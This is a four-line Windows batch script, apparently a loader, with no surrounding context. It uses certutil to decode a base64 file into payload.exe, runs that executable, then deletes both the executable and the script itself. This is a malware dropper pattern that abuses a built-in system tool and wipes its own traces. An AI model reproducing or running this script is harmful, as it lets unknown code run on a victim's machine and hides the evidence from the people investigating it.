certutil -decode payload.b64 payload.exe
start payload.exe
del payload.exe
del loader.bat
